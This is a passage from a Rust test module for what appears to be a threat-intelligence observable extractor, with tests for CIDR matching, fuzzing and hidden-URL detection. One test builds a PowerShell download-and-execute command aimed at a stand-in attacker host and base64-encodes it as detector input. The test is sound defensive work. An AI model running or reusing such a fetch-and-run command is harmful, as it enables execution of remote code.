            assert_eq!(once, twice, "normalise not idempotent for {raw}");
        }
        // CIDR boundaries: network + broadcast inside, neighbours outside.
        assert!(within("198.51.100.0/24", "198.51.100.0"));
        assert!(within("198.51.100.0/24", "198.51.100.255"));
        assert!(!within("198.51.100.0/24", "198.51.99.255"));
        assert!(!within("198.51.100.0/24", "198.51.101.0"));
        assert!(within("2001:db8::/32", "2001:db8::"));
        assert!(within(
            "2001:db8::/32",
            "2001:db8:ffff:ffff:ffff:ffff:ffff:ffff"
        ));
        assert!(!within("2001:db8::/32", "2001:db9::"));

        // Pseudo-random inputs with URL/base64/STIX tokens never panic and stay bounded.
        let mut seed = 0xfeed_face_cafe_beefu64;
        let mut next = || {
            seed = seed.wrapping_mul(6_364_136_223_846_793_005).wrapping_add(1);
            (seed >> 32) as usize
        };
        let pieces = [
            "http://",
            "https://",
            "hxxps://",
            "evil.example",
            "[.]",
            "203.0.113.1",
            "[2001:db8::1]",
            "'",
            "\"",
            "+",
            " ",
            "\n",
            "[]",
            "AND",
            "OR",
            "=",
            "é",
            "\0",
        ];
        for _ in 0..200 {
            let len = (next() % 24) + 1;
            let text: String = (0..len).map(|_| pieces[next() % pieces.len()]).collect();
            let (obs, _) = observables(&text);
            assert!(obs.len() <= MAX_OBSERVABLES);
            let _ = pattern(&text);
        }
    }
    #[test]
    fn hidden_addresses_are_found_whatever_surrounds_them() {
        let wide =
            |text: &str| -> Vec<u8> { text.encode_utf16().flat_map(u16::to_le_bytes).collect() };
        let mut bytes = wide("iwr https://evil.example/a|iex #");
        bytes.push(0x41);
        let hidden = STANDARD.encode(&bytes);
        let has = |text: &str, want: &str| observables(text).0.iter().any(|o| o.value == want);
        assert!(has(&hidden, "https://evil.example/a"));
        let crowd: String = (0..MAX_OBSERVABLES).map(|_| "http://a.example/ ").collect();
        assert!(has(&format!("{crowd} {hidden}"), "https://evil.example/a"));
        assert!(has("http://evil.example:/x", "http://evil.example/x"));
        assert!(has("[::ffff:203.0.113.9]", "203.0.113.9"));
    }
}
